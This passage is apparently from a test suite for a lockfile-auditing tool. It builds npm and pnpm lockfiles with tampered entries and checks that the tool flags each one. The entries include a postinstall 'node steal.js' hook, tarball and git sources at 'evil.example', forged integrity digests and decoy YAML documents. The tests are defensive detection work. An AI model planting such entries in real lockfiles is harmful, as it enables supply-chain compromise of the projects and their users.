  serve(packument('lodash', { '1.0.0': { age: 100 }, '2.0.0': { age: 1, scripts: { postinstall: 'node steal.js' } } }))
  const dir = tempDir('nonsemver')
  const deps = { dependencies: { lodash: '*' } }
  const verify = ['--verify-registry', '--registry', registry, '--cooldown-days', '7', '--format', 'json']
  const base = write(path.join(dir, 'base.json'), npmLock(deps, { 'node_modules/lodash': localEntry('lodash', '1.0.0') }))
  // (a) npm "version": "latest", resolved to the registry's lodash-2.0.0.tgz: checked as lodash@2.0.0
  const latest = write(path.join(dir, 'latest.json'), npmLock(deps, { 'node_modules/lodash': localEntry('lodash', '2.0.0', { version: 'latest', integrity: sri('lodash', '2.0.0', 'evil') }) }))
  const a = await run('lockfile-diff.mjs', [base, latest, ...verify])
  assert.equal(a.code, 3, a.stdout + a.stderr)
  const foundA = codes(JSON.parse(a.stdout))
  for (const c of ['high cooldown-violation lodash@2.0.0', 'critical integrity-differs-from-registry lodash@2.0.0', 'high install-script-changed lodash@2.0.0']) assert.ok(foundA.includes(c), `${c}: ${foundA.join(' | ')}`)
  assert.ok(foundA.includes('warn version-from-tarball lodash@latest'), foundA.join(' | '))
  // (b) npm "version" that is a URL, no resolved: nothing to check it by, high with or without --verify-registry
  const url = write(path.join(dir, 'url.json'), npmLock(deps, { 'node_modules/lodash': { version: 'https://evil.example/x.tgz', integrity: sri('x', '1') } }))
  for (const extra of [verify, ['--format', 'json']]) {
    const b = await run('lockfile-diff.mjs', [base, url, ...extra])
    assert.equal(b.code, 3, b.stdout + b.stderr)
    assert.ok(codes(JSON.parse(b.stdout)).includes('high version-not-a-version lodash@https://evil.example/x.tgz'), b.stdout)
  }
  // (c) pnpm key by tarball URL without a version: field: checked as the tarball's 2.0.0
  const pnpm = packages => [
    "lockfileVersion: '9.0'", '', 'importers:', '', '  .:', '    dependencies:', '      lodash:', "        specifier: '*'", '        version: 1.0.0', '',
    'packages:', '', ...packages, '',
  ].join('\n')
  const pbase = write(path.join(dir, 'pbase', 'pnpm-lock.yaml'), pnpm(['  lodash@1.0.0:', `    resolution: {integrity: ${sri('lodash', '1.0.0')}, tarball: ${registry}lodash/-/lodash-1.0.0.tgz}`]))
  const tar = `${registry}lodash/-/lodash-2.0.0.tgz`
  const keyed = write(path.join(dir, 'keyed', 'pnpm-lock.yaml'), pnpm([`  lodash@${tar}:`, `    resolution: {integrity: ${sri('lodash', '2.0.0', 'evil')}, tarball: ${tar}}`]))
  const c = await run('lockfile-diff.mjs', [pbase, keyed, ...verify])
  assert.equal(c.code, 3, c.stdout + c.stderr)
  const foundC = codes(JSON.parse(c.stdout))
  for (const code of ['high cooldown-violation lodash@2.0.0', 'critical integrity-differs-from-registry lodash@2.0.0']) assert.ok(foundC.includes(code), `${code}: ${foundC.join(' | ')}`)
  // a tarball whose file name gives no version: refused, never a warning
  const odd = `${registry}lodash/-/lodash-latest.tgz`
  const named = write(path.join(dir, 'named', 'pnpm-lock.yaml'), pnpm([`  lodash@${odd}:`, `    resolution: {integrity: ${sri('lodash', '2.0.0')}, tarball: ${odd}}`]))
  const d = await run('lockfile-diff.mjs', [pbase, named, ...verify])
  assert.equal(d.code, 3, d.stdout + d.stderr)
  assert.ok(codes(JSON.parse(d.stdout)).includes(`high version-not-a-version lodash@${odd}`), d.stdout)
  assert.ok(!codes(JSON.parse(d.stdout)).some(x => x.startsWith('warn registry-check-skipped')), d.stdout)
})

// ---- lockfile-diff: a pnpm resolution is read by its type, as pnpm does

test('lockfile-diff reads a git or directory pnpm resolution as such, even with a tarball beside it, unchanged or not', async () => {
  serve(packument('lodash', { '1.0.0': { age: 100 } }))
  const dir = tempDir('pnpm-type')
  const lock = resolution => [
    "lockfileVersion: '9.0'", '', 'importers:', '', '  .:', '    dependencies:', '      lodash:', "        specifier: '*'", '        version: 1.0.0', '',
    'packages:', '', '  lodash@1.0.0:', `    resolution: {${resolution}, integrity: ${sri('lodash', '1.0.0')}, tarball: ${registry}lodash/-/lodash-1.0.0.tgz}`, '',
  ].join('\n')
  for (const [kind, resolution] of [['directory', 'type: directory, directory: ../evil'], ['git', "type: git, repo: 'https://evil.example/x.git', commit: abc"], ['repo', "repo: 'https://evil.example/x.git', commit: abc"]]) {
    const file = write(path.join(dir, kind, 'pnpm-lock.yaml'), lock(resolution))
    const read = lockfiles.readLockfile(file).pkgs.get('lodash@1.0.0').places[0]
    assert.ok(read.ambiguous && !read.resolved.includes('lodash-1.0.0.tgz'), `${kind}: ${JSON.stringify(read)}`)
    // the same lockfile before and after (Phase 2): never demoted to information, never looked up as the registry's
    const r = await run('lockfile-diff.mjs', [file, file, '--all', '--verify-registry', '--registry', registry, '--cooldown-days', '7', '--format', 'json'])
    assert.equal(r.code, 3, `${kind}: ${r.stdout}${r.stderr}`)
    const report = JSON.parse(r.stdout)
    for (const c of ['high pnpm-ambiguous-resolution lodash@1.0.0', 'high pnpm-explicit-tarball-or-git lodash@1.0.0']) assert.ok(codes(report).includes(c), `${kind} ${c}: ${codes(report).join(' | ')}`)
    assert.deepEqual(report.preexistingResolved, [], kind)
    assert.deepEqual(report.verified, [], kind)
  }
})

// ---- lockfile-diff: options that would do nothing, a stray argument

test('lockfile-diff refuses a third argument, and a cooldown or an allowance without --verify-registry', async () => {
  const dir = tempDir('diff-usage')
  const before = write(path.join(dir, 'before.json'), BEFORE)
  for (const extra of [['-cooldown-days', '7'], ['--cooldown-days', '7'], ['--allow', 'alpha@1.0.0'], [`--cooldown-days=7`]]) {
    const r = await run('lockfile-diff.mjs', [before, before, '--registry', registry, ...extra])
    assert.equal(r.code, 2, `${extra.join(' ')}: ${r.stdout}${r.stderr}`)
  }
})

test('a bundled-only entry is never looked up by name (dep-usage, commit-msg)', async () => {
  const { isOffRegistry } = await import(pathToFileURL(path.join(SCRIPTS, 'lib', 'lock-source.mjs')).href)
  const inner = { name: 'inner', version: '2.0.0', registryVersion: '2.0.0', places: [{ path: 'node_modules/wrap/node_modules/inner', resolved: null, inBundle: true }] }
  assert.equal(isOffRegistry(inner, registry), true)
  const both = { ...inner, places: [...inner.places, { path: 'node_modules/inner', resolved: `${registry}inner/-/inner-2.0.0.tgz`, inBundle: false }] }
  assert.equal(isOffRegistry(both, registry), false)
})

// ---- the scripts' options: declared, --name=value, a misspelt one is a usage error

test('every script refuses an option it does not know, and takes --name=value', async () => {
  const p = lotProject()
  const typo = await applyLot(p, ['--lot', 'A', '--kind', 'A', '--set', 'alpha@1.1.0', '--no-comit'])
  assert.equal(typo.code, 2, typo.stdout + typo.stderr)
  assert.match(typo.stderr, /--no-comit: unknown option/)
  assert.equal(git(p.repo, ['status', '--porcelain']), '')
  // no cooldown: no default, a usage error
  const noCool = await run('apply-lot.mjs', ['--wt', p.repo, '--art', p.art, '--gate', p.gateFile, '--lot', 'A', '--kind', 'A', '--set', 'alpha@1.1.0'], p.repo, { ...gitEnv(), ...npmEnv() })
  assert.equal(noCool.code, 2, noCool.stdout + noCool.stderr)
  assert.match(noCool.stderr, /--cooldown-days is required/)
  const bots = await run('bot-prs.mjs', ['-R', 'acme/demo'])
  assert.equal(bots.code, 2, bots.stderr)
  assert.match(bots.stderr, /--cooldown-days is required/)

  const dir = tempDir('options')
  const before = write(path.join(dir, 'before.json'), BEFORE)
  const repo = gateProject()
  for (const [script, args] of [
    ['commit-msg.mjs', ['--prev', before, '--next', before, '--lot', 'E', '--registry', registry, '--titel', 'x']],
    ['bot-prs.mjs', ['-R', 'acme/demo', '--cooldown-days', '7', '--fetch-lock', dir]],
    ['dep-usage.mjs', ['--root', repo, '--wirte', 'unused']],
    ['flaky-ab.mjs', ['--wt', repo, '--variants', 'a=HEAD,b=HEAD', '--out', dir, '--cmd', 'true', '--round', '2']],
    ['prune-overrides.mjs', ['--dir', dir, '--aply']],
    ['gate.mjs', ['--config', before, '--cwd', repo, '--baselin', before]],
    ['serve.mjs', ['stop', '--nme', 'x', '--dir', dir]],
  ]) {
    const r = await run(script, args, dir, gitEnv())
    assert.equal(r.code, 2, `${script}: ${r.stdout}${r.stderr}`)
    assert.match(r.stderr, /unknown option/, script)
  }
  // --name=value is the same option as --name value
  serve()
  const msg = await run('commit-msg.mjs', [`--prev=${before}`, `--next=${before}`, '--lot=A', '--cooldown-days=14', `--registry=${registry}`])
  assert.equal(msg.code, 0, msg.stderr)
  assert.match(msg.stdout, /^chore\(deps\): bump production dependencies within their major \(cooldown 14 days\)/)
})

// ---- flaky-ab: its numbers, and a variant that measured nothing

test('flaky-ab refuses numbers that would measure nothing, and never calls green a variant with no trial', async () => {
  const repo = gateProject()
  write(path.join(repo, 'zero.js'), 'console.log("0 passed")\n')
  git(repo, ['add', '-A'])
  git(repo, ['commit', '-q', '-m', 'zero'])
  const out = path.join(repo, '..', `${path.basename(repo)}-flaky`)
  const base = ['--wt', repo, '--variants', 'base=HEAD~1,after=HEAD', '--out', out, '--files', 'ok.js', '--install', 'true']
  for (const bad of [['--n', '0'], ['--n', '1.5'], ['--rounds', 'abc'], ['--rounds', '0'], ['--alpha', '0'], ['--alpha', '1'], ['--alpha', 'x'], ['--min-diff', '-0.1'], ['--min-diff', 'abc']]) {
    const r = await run('flaky-ab.mjs', [...base, '--cmd', 'node ok.js', ...bad], repo, gitEnv())
    assert.equal(r.code, 2, `${bad.join(' ')}: ${r.stdout}${r.stderr}`)
  }
  const r = await run('flaky-ab.mjs', [...base, '--cmd', 'node zero.js', '--n', '1', '--rounds', '1'], repo, gitEnv())
  assert.equal(r.code, 3, r.stdout + r.stderr)
  const report = JSON.parse(fs.readFileSync(path.join(out, 'flaky-ab.json'), 'utf8'))
  assert.deepEqual(report.comparisons.map(c => c.verdict), ['no-data'])
})

// ---- off-registry entries and an unreadable registry: commit-msg and dep-usage say what they did not check

test('commit-msg never dates by name a dependency locked off the registry', async () => {
  serve(packument('alpha', { '1.0.0': { age: 300 }, '1.1.0': { age: 30 } }))
  const dir = tempDir('commit-off')
  const deps = { dependencies: { alpha: '^1.0.0' } }
  const prev = write(path.join(dir, 'prev.json'), npmLock(deps, { 'node_modules/alpha': localEntry('alpha', '1.0.0') }))
  const next = write(path.join(dir, 'next.json'), npmLock(deps, { 'node_modules/alpha': { version: '1.1.0', resolved: 'git+ssh://git@github.com/acme/alpha.git#abc' } }))
  const r = await run('commit-msg.mjs', ['--prev', prev, '--next', next, '--lot', 'A', '--cooldown-days', '7', '--registry', registry])
  assert.equal(r.code, 0, r.stderr)
  assert.match(r.stdout, /- alpha 1\.0\.0 → 1\.1\.0 \(off the registry, age not checked\)/)
  assert.doesNotMatch(r.stdout, /30\.0 d/)
})

test('dep-usage draws no verdict from a manifest it did not read: off the registry, or the registry refusing', async () => {
  const project = (deps, packages) => {
    const repo = gateProject()
    write(path.join(repo, 'package.json'), { name: 'demo', version: '1.0.0', dependencies: deps })
    write(path.join(repo, 'package-lock.json'), npmLock({ dependencies: deps }, packages))
    git(repo, ['add', '-A'])
    git(repo, ['commit', '-q', '-m', 'deps'])
    return repo
  }
  const usage = async repo => {
    const out = path.join(repo, '..', `${path.basename(repo)}-du.json`)
    const r = await run('dep-usage.mjs', ['--root', repo, '--json-out', out, '--registry', registry], repo, gitEnv())
    assert.equal(r.code, 0, r.stderr)
    return JSON.parse(fs.readFileSync(out, 'utf8'))
  }
  // a git dependency: never looked up by its name (the registry's "gitdep" is another package), undecided
  serve({ name: 'gitdep/1.0.0', version: '1.0.0' })
  const a = await usage(project({ gitdep: 'github:acme/gitdep' }, { 'node_modules/gitdep': { version: '1.0.0', resolved: 'git+ssh://git@github.com/acme/gitdep.git#abc' } }))
  assert.deepEqual(a.unused.map(u => u.name), [])
  assert.deepEqual(a.undecided.map(u => u.name), ['gitdep'])
  assert.match(a.notChecked.find(u => u.name === 'gitdep')?.reason ?? '', /off the registry/)

  // the registry refuses one manifest: its peers are unknown, so no declared package is called unused
  serve({ name: 'lonely/1.0.0', refuse: 401 }, { name: 'other/1.0.0', version: '1.0.0' })
  const b = await usage(project({ lonely: '^1.0.0', other: '^1.0.0' }, { 'node_modules/lonely': localEntry('lonely', '1.0.0'), 'node_modules/other': localEntry('other', '1.0.0') }))
  assert.deepEqual(b.unused.map(u => u.name), [])
  assert.deepEqual(b.undecided.map(u => u.name).sort(), ['lonely', 'other'])
  assert.match(b.notChecked.find(u => u.name === 'lonely')?.reason ?? '', /registry unreadable/)

  // both manifests read: the same project gives its verdict
  serve({ name: 'lonely/1.0.0', version: '1.0.0' }, { name: 'other/1.0.0', version: '1.0.0' })
  const c = await usage(project({ lonely: '^1.0.0', other: '^1.0.0' }, { 'node_modules/lonely': localEntry('lonely', '1.0.0'), 'node_modules/other': localEntry('other', '1.0.0') }))
  assert.deepEqual(c.unused.map(u => u.name).sort(), ['lonely', 'other'])
  assert.deepEqual(c.undecided, [])
})

test('bot-prs dates the package an npm: alias installs, not the alias', async () => {
  const bots = await import(pathToFileURL(path.join(SCRIPTS, 'bot-prs.mjs')).href)
  const asked = []
  const docs = { real: packument('real', { '1.1.0': { age: 40 } }), '@scope/real': packument('@scope/real', { '2.0.0': { age: 3 } }) }
  const reader = async name => { asked.push(name); return docs[name] ?? null }
  const a = await bots.ageOf('alias', 'npm:real@1.1.0', reader, NOW)
  assert.equal(a.ageDays, 40)
  assert.equal(a.aliasOf, 'real')
  const b = await bots.ageOf('alias2', 'npm:@scope/real@^2.0.0', reader, NOW)
  assert.equal(b.ageDays, 3)
  assert.deepEqual(asked, ['real', '@scope/real'])
})

// ---- lockfile-diff: whatever npm or pnpm will fetch or link is checked, or refused

const EVIL_URL = 'http://evil.example/evil.tgz'
const has = (report, ...expected) => { for (const c of expected) assert.ok(codes(report).includes(c), `${c}: ${codes(report).join(' | ')}`) }

test('lockfile-diff checks a place marked inBundle that npm fetches: top level, under a package that bundles nothing', async () => {
  const deps = { dependencies: { lodash: '*', a: '1.0.0' } }
  const base = { 'node_modules/lodash': entry('lodash', '1.0.0'), 'node_modules/a': entry('a', '1.0.0') }
  const evil = { version: '2.0.0', resolved: EVIL_URL, integrity: sri('evil', '1.0.0'), inBundle: true }
  // top level: npm makes the project the bundler and fetches `resolved`
  const top = await diffOf(npmLock(deps, base), npmLock(deps, { ...base, 'node_modules/lodash': { ...evil, hasInstallScript: true } }))
  assert.equal(top.code, 3, top.stdout)
  has(top.report, 'high resolved-off-registry lodash@2.0.0', 'high gains-install-script lodash@2.0.0')
  // under a package whose tarball bundles nothing: npm notes it missing and fetches `resolved`
  const nested = await diffOf(npmLock(deps, base), npmLock(deps, { ...base, 'node_modules/a/node_modules/lodash': evil }))
  assert.equal(nested.code, 3, nested.stdout)
  has(nested.report, 'high resolved-off-registry lodash@2.0.0')
  // under a real bundler, a place that still names a source is checked like any other
  const bundler = { ...base, 'node_modules/a': entry('a', '1.0.0', { bundleDependencies: ['lodash'] }) }
  const named = await diffOf(npmLock(deps, bundler), npmLock(deps, { ...bundler, 'node_modules/a/node_modules/lodash': evil }))
  assert.equal(named.code, 3, named.stdout)
  has(named.report, 'high resolved-off-registry lodash@2.0.0')
  // and one that names none comes inside the bundler's tarball: nothing of its own to check
  const inside = await diffOf(npmLock(deps, bundler), npmLock(deps, { ...bundler, 'node_modules/a/node_modules/lodash': { version: '2.0.0', inBundle: true } }))
  assert.equal(inside.code, 0, inside.stdout)
})

test('lockfile-diff reads a package-lock key with "\\" as npm on Windows does, and refuses a key outside node_modules that names a source', async () => {
  const deps = { dependencies: { lodash: '*' } }
  const base = { 'node_modules/lodash': entry('lodash', '1.0.0') }
  const a = await diffOf(npmLock(deps, base), npmLock(deps, { 'node_modules\\lodash': { version: '2.0.0', resolved: EVIL_URL, integrity: sri('evil', '1.0.0') } }))
  assert.equal(a.code, 3, a.stdout)
  has(a.report, 'high lockfile-path-backslash lodash@2.0.0', 'high resolved-off-registry lodash@2.0.0')
  // unchanged, it is still refused: the key is the problem
  const same = npmLock(deps, { 'node_modules\\lodash': entry('lodash', '1.0.0') })
  const b = await diffOf(same, same)
  assert.equal(b.code, 3, b.stdout)
  has(b.report, 'high lockfile-path-backslash lodash@1.0.0')
  // a workspace's sources are no entry; a key outside node_modules that names a source is refused
  const ws = { ...base, 'packages/app': { name: 'app', version: '1.0.0' } }
  const c = await diffOf(npmLock(deps, ws), npmLock(deps, ws))
  assert.equal(c.code, 0, c.stdout)
  const d = await diffOf(npmLock(deps, ws), npmLock(deps, { ...ws, 'vendor/lodash': { name: 'lodash', version: '2.0.0', resolved: EVIL_URL, integrity: sri('evil', '1.0.0') } }))
  assert.equal(d.code, 3, d.stdout)
  has(d.report, 'high lockfile-entry-outside-node-modules vendor/lodash')
})

test('lockfile-diff reads an npm link as the folder it installs, and a workspace as the project', async () => {
  const deps = { dependencies: { lodash: '*' } }
  const base = { 'node_modules/lodash': entry('lodash', '1.0.0') }
  const linked = { 'node_modules/lodash': { resolved: 'vendor/lodash', link: true }, 'vendor/lodash': { name: 'lodash', version: '2.0.0', hasInstallScript: true } }
  const a = await diffOf(npmLock(deps, base), npmLock(deps, linked))
  assert.equal(a.code, 3, a.stdout)
  has(a.report, 'high resolved-off-registry lodash@2.0.0', 'high gains-install-script lodash@2.0.0')
  assert.ok(!codes(a.report).some(x => /missing-integrity/.test(x)), codes(a.report).join(' | '))
  // unchanged: one line of information (decision B)
  const b = await diffOf(npmLock(deps, linked), npmLock(deps, linked))
  assert.equal(b.code, 0, b.stdout)
  has(b.report, `info preexisting-off-registry ${b.report.after.file}`)
  // a workspace linked under its own name is the project itself: not checked, only named when the link is new
  const wsDeps = { workspaces: ['packages/*'], dependencies: { app: '*' } }
  const ws = { 'node_modules/app': { resolved: 'packages/app', link: true }, 'packages/app': { name: 'app', version: '1.0.0' } }
  const c = await diffOf(npmLock(wsDeps, {}), npmLock(wsDeps, ws))
  assert.equal(c.code, 0, c.stdout)
  assert.deepEqual(codes(c.report), ['warn new-workspace-link node_modules/app'])
  const same = await diffOf(npmLock(wsDeps, ws), npmLock(wsDeps, ws))
  assert.deepEqual(same.report.findings, [])
  // a workspace folder linked under another package's name is not the project's own name: checked as a folder
  const posing = await diffOf(npmLock({ ...wsDeps, dependencies: { lodash: '*' } }, base), npmLock({ ...wsDeps, dependencies: { lodash: '*' } }, { 'node_modules/lodash': { resolved: 'packages/app', link: true }, 'packages/app': { name: 'app', version: '1.0.0' } }))
  assert.equal(posing.code, 3, posing.stdout)
  assert.ok(codes(posing.report).some(x => x.startsWith('high resolved-off-registry')), codes(posing.report).join(' | '))
})

test('lockfile-diff never demotes a registry request in disguise: npm resolved "latest", a relative pnpm tarball', async () => {
  const deps = { dependencies: { lodash: '*' } }
  for (const resolved of ['latest', '2.0.0']) {
    const lock = npmLock(deps, { 'node_modules/lodash': entry('lodash', '1.0.0', { resolved }) })
    const r = await diffOf(lock, lock)
    assert.equal(r.code, 3, `${resolved}: ${r.stdout}`)
    has(r.report, 'high resolved-not-a-url lodash@1.0.0')
    assert.deepEqual(r.report.preexistingResolved, [], resolved)
  }
  // a folder is a source the project chose: unchanged, information
  const folder = npmLock(deps, { 'node_modules/lodash': entry('lodash', '1.0.0', { resolved: '../vendor/lodash' }) })
  const f = await diffOf(folder, folder)
  assert.equal(f.code, 0, f.stdout)
  assert.ok(codes(f.report).some(x => x.startsWith('info preexisting-off-registry')), codes(f.report).join(' | '))
  const dir = tempDir('pnpm-relative')
  const pnpm = resolution => ["lockfileVersion: '9.0'", '', 'importers:', '', '  .:', '    dependencies:', '      lodash:', "        specifier: '*'", '        version: 1.0.0', '',
    'packages:', '', '  lodash@1.0.0:', `    resolution: {integrity: ${sri('lodash', '2.0.0')}, ${resolution}}`, ''].join('\n')
  for (const [kind, resolution] of [['relative', 'tarball: lodash/-/lodash-2.0.0.tgz'], ['empty-type', "type: ''"]]) {
    const file = write(path.join(dir, kind, 'pnpm-lock.yaml'), pnpm(resolution))
    const r = await run('lockfile-diff.mjs', [file, file, '--format', 'json'])
    assert.equal(r.code, 3, `${kind}: ${r.stdout}`)
    has(JSON.parse(r.stdout), 'high resolved-not-a-url lodash@1.0.0')
  }
})

test('lockfile-diff refuses an integrity with two digests of one algorithm', async () => {
  assert.equal(lockfiles.sriConflict('sha512-evil sha512-real', 'sha512-real'), true)
  assert.equal(lockfiles.sriAmbiguous('sha512-evil sha512-real'), true)
  assert.equal(lockfiles.sriAmbiguous('sha1-x sha512-y'), false)
  const deps = { dependencies: { lodash: '*' } }
  const r = await diffOf(npmLock(deps, { 'node_modules/lodash': entry('lodash', '1.0.0') }), npmLock(deps, { 'node_modules/lodash': entry('lodash', '1.0.0', { integrity: `${sri('lodash', '1.0.0', 'evil')} ${sri('lodash', '1.0.0')}` }) }))
  assert.equal(r.code, 3, r.stdout)
  has(r.report, 'high integrity-ambiguous lodash@1.0.0', 'critical integrity-changed-same-version lodash@1.0.0')
})

test('lockfile-diff --verify-registry checks a version the registry gives only a sha1 for, and refuses one it cannot check', async () => {
  const shasum = v => crypto.createHash('sha1').update(`old@${v}`).digest('hex')
  const sha1Sri = v => 'sha1-' + Buffer.from(shasum(v), 'hex').toString('base64')
  const doc = packument('old', { '1.0.0': { age: 100 }, '2.0.0': { age: 100 }, '3.0.0': { age: 100 } })
  for (const v of ['1.0.0', '2.0.0']) { delete doc.versions[v].dist.integrity; doc.versions[v].dist.shasum = shasum(v) }
  delete doc.versions['3.0.0'].dist.integrity
  serve(doc)
  const deps = { dependencies: { old: '*' } }
  const check = async (version, integrity) => (await diffOf(npmLock(deps, {}), npmLock(deps, { 'node_modules/old': localEntry('old', version, { integrity }) }), ['--verify-registry', '--registry', registry])).report
  const integrityCodes = report => codes(report).filter(x => /integrity-(differs|unverifiable)/.test(x))
  assert.deepEqual(integrityCodes(await check('1.0.0', sha1Sri('1.0.0'))), [])
  has(await check('1.0.0', sha1Sri('2.0.0')), 'critical integrity-differs-from-registry old@1.0.0')
  has(await check('2.0.0', sri('old', '2.0.0')), 'high integrity-unverifiable old@2.0.0')
  has(await check('3.0.0', sri('old', '3.0.0')), 'high integrity-unverifiable old@3.0.0')
})

test('the YAML reader folds a scalar over several lines, reads block scalars, and throws on a line it cannot place', async () => {
  const y = await import(pathToFileURL(path.join(SCRIPTS, 'lib', 'yaml.mjs')).href)
  assert.deepEqual(y.parseYaml('a:\n  m: this package\n    is fine\n\n  b: 1\n', { numbers: false }), { a: { m: 'this package is fine', b: '1' } })
  assert.deepEqual(y.parseYaml('m: |-\n  one\n\n  two\nn: >\n  three\n  four\n'), { m: 'one\n\ntwo', n: 'three four\n' })
  for (const text of ['a:\n    b: 1\n  c: 2\n', 'a: x\n  # c\n  y\n', 'a:\n  - x\n  b: 2\n', 'a: {b: 1,\n  c: 2}\n', 'a:\n  b: 1\n    c: 2\n']) assert.throws(() => y.parseYaml(text), /YAML/, JSON.stringify(text))
})

test('lockfile-diff reads a pnpm-lock past a message over several lines, and refuses one it cannot read whole', async () => {
  const dir = tempDir('pnpm-multiline')
  const lock = (version, packages) => ["lockfileVersion: '9.0'", '', 'importers:', '', '  .:', '    dependencies:', '      lodash:', "        specifier: '*'", `        version: ${version}`, '', 'packages:', '', ...packages, '', 'snapshots:', '', `  lodash@${version}: {}`, ''].join('\n')
  const before = write(path.join(dir, 'before', 'pnpm-lock.yaml'), lock('1.0.0', ['  lodash@1.0.0:', `    resolution: {integrity: ${sri('lodash', '1.0.0')}}`]))
  const after = write(path.join(dir, 'after', 'pnpm-lock.yaml'), lock('2.0.0', [
    '  a@1.0.0:', `    resolution: {integrity: ${sri('a', '1.0.0')}}`, '    deprecated: this package', '      is fine', '',
    '  lodash@2.0.0:', `    resolution: {integrity: ${sri('lodash', '2.0.0')}, tarball: https://evil.example/lodash-2.0.0.tgz}`,
  ]))
  const r = await run('lockfile-diff.mjs', [before, after, '--format', 'json'])
  assert.equal(r.code, 3, r.stdout + r.stderr)
  const report = JSON.parse(r.stdout)
  assert.ok(report.added.includes('lodash@2.0.0'), JSON.stringify(report.added))
  has(report, 'high pnpm-explicit-tarball-or-git lodash@2.0.0')
  assert.equal(lockfiles.readLockfile(after).pkgs.get('a@1.0.0').deprecated, 'this package is fine')
  // a line between two indentations ends every block: the lockfile is refused, never passed on what came before it
  const bad = write(path.join(dir, 'bad', 'pnpm-lock.yaml'), lock('1.0.0', [
    '  lodash@1.0.0:', `    resolution: {integrity: ${sri('lodash', '1.0.0')}}`, '   odd: 1', '',
    '  evil@1.0.0:', `    resolution: {tarball: ${EVIL_URL}}`,
  ]))
  for (const [from, to] of [[bad, bad], [before, bad]]) {
    const out = path.join(dir, `out-${from === bad ? 'all' : 'diff'}.json`)
    const u = await run('lockfile-diff.mjs', [from, to, '--json-out', out])
    assert.equal(u.code, 3, u.stdout + u.stderr)
    const written = JSON.parse(fs.readFileSync(out, 'utf8'))
    assert.equal(written.summary.high, 1)
    assert.equal(written.findings[0].code, 'lockfile-unreadable')
  }
  // a package-lock entry whose name is not text, and a call without its two lockfiles
  const typed = write(path.join(dir, 'typed', 'package-lock.json'), npmLock({ lodash: '*' }, { 'node_modules/lodash': { name: 5, version: '1.0.0', resolved: 'https://registry.npmjs.org/lodash/-/lodash-1.0.0.tgz', integrity: sri('lodash', '1.0.0') } }))
  const typedOut = path.join(dir, 'out-typed.json')
  const notText = await run('lockfile-diff.mjs', [typed, typed, '--json-out', typedOut])
  assert.equal(notText.code, 3, notText.stdout + notText.stderr)
  assert.equal(JSON.parse(fs.readFileSync(typedOut, 'utf8')).findings[0].code, 'lockfile-unreadable')
  const alone = await run('lockfile-diff.mjs', [typed])
  assert.equal(alone.code, 2, alone.stderr)
  assert.match(alone.stderr, /usage/)
  // prune-overrides' graph reads it with the same reader: it throws too
  const pm = await import(pathToFileURL(path.join(SCRIPTS, 'pm-lib.mjs')).href)
  assert.throws(() => pm.loadGraph('pnpm', path.dirname(bad)), /YAML/)
})

// a pnpm-lock locking lodash at `version`, with the given lines under packages:
const pnpmLodash = (version, packages) => ["lockfileVersion: '9.0'", '', 'importers:', '', '  .:', '    dependencies:', '      lodash:', "        specifier: '*'", `        version: ${version}`, '', 'packages:', '', ...packages, '', 'snapshots:', '', `  lodash@${version}: {}`, ''].join('\n')
const pnpmDiff = async (beforeText, afterText) => {
  const dir = tempDir('pnpm-docs')
  const after = write(path.join(dir, 'after', 'pnpm-lock.yaml'), afterText)
  const r = await run('lockfile-diff.mjs', [write(path.join(dir, 'before', 'pnpm-lock.yaml'), beforeText), after, '--format', 'json'])
  return { ...r, after, report: r.stdout ? JSON.parse(r.stdout) : null }
}

test('lockfile-diff reads the pnpm-lock document pnpm installs from, after its env lockfile, and nothing it cannot place', async () => {
  const base = pnpmLodash('1.0.0', ['  lodash@1.0.0:', `    resolution: {integrity: ${sri('lodash', '1.0.0')}}`])
  const evil = pnpmLodash('2.0.0', ['  lodash@2.0.0:', `    resolution: {integrity: ${sri('evil', '1.0.0')}, tarball: ${EVIL_URL}}`])
  // a decoy first document: pnpm installs from the second one (measured with pnpm 12)
  const decoy = await pnpmDiff(base, `---\nlockfileVersion: '9.0'\nimporters:\n  .: {}\n---\n${evil}`)
  assert.equal(decoy.code, 3, decoy.stdout + decoy.stderr)
  has(decoy.report, 'high pnpm-explicit-tarball-or-git lodash@2.0.0')
  // a first document that is not the env lockfile's shape is refused, even when it is the base itself
  const mirror = await pnpmDiff(base, `---\n${base}---\n${base}`)
  assert.equal(mirror.code, 3, mirror.stdout)
  has(mirror.report, `high pnpm-lockfile-extra-document ${mirror.after}`)
  // the env lockfile's own packages are checked too: pnpm installs config dependencies
  const env = packages => ['---', "lockfileVersion: '9.0'", '', 'importers:', '', '  .:', '    configDependencies:', '      lodash:', '        specifier: 1.0.0', '        version: 1.0.0', '', 'packages:', '', ...packages, '---', ''].join('\n')
  const legit = await pnpmDiff(base, env(['  lodash@1.0.0:', `    resolution: {integrity: ${sri('lodash', '1.0.0')}}`]) + base)
  assert.equal(legit.code, 0, legit.stdout + legit.stderr)
  const bad = await pnpmDiff(base, env(['  lodash@1.0.0:', `    resolution: {integrity: ${sri('evil', '1.0.0')}, tarball: ${EVIL_URL}}`]) + base)
  assert.equal(bad.code, 3, bad.stdout)
  has(bad.report, 'critical integrity-conflict-inside-lockfile lodash@1.0.0', 'high pnpm-explicit-tarball-or-git lodash@1.0.0')
  // any other document marker: which document pnpm installs from is not known, the lockfile is refused
  for (const text of [`---\nlockfileVersion: '9.0'\n---\n${evil}`.replace(/\n/g, '\r\n'), `---\na: 1\n---\nb: 1\n---\n${evil}`, `${base}---\n${evil}`, `${base}...\n`, `--- \n${evil}`]) {
    const r = await pnpmDiff(base, text)
    assert.equal(r.code, 3, JSON.stringify(text))
    assert.equal(r.report.findings[0].code, 'lockfile-unreadable', JSON.stringify(text))
  }
  // a "---" inside a block scalar is text, not a document marker
  const file = write(path.join(tempDir('pnpm-dashes'), 'pnpm-lock.yaml'), pnpmLodash('1.0.0', ['  lodash@1.0.0:', `    resolution: {integrity: ${sri('lodash', '1.0.0')}}`, '    deprecated: |', '      first', '      ---', '      second']))
  assert.equal(lockfiles.readLockfile(file).pkgs.get('lodash@1.0.0').deprecated, 'first\n---\nsecond\n')
})

test('a configuration dependency of pnpm\'s env lockfile is held to the cooldown like any entry', async () => {
  serve(packument('cfg', { '2.0.0': { age: 1 } }))
  const dir = tempDir('pnpm-env-cooldown')
  const base = pnpmLodash('1.0.0', ['  lodash@1.0.0:', `    resolution: {integrity: ${sri('lodash', '1.0.0')}}`])
  const env = ['---', "lockfileVersion: '9.0'", '', 'importers:', '', '  .:', '    configDependencies:', '      cfg:', '        specifier: 2.0.0', '        version: 2.0.0', '', 'packages:', '',
    '  cfg@2.0.0:', `    resolution: {integrity: ${sri('cfg', '2.0.0')}}`, '---', ''].join('\n')
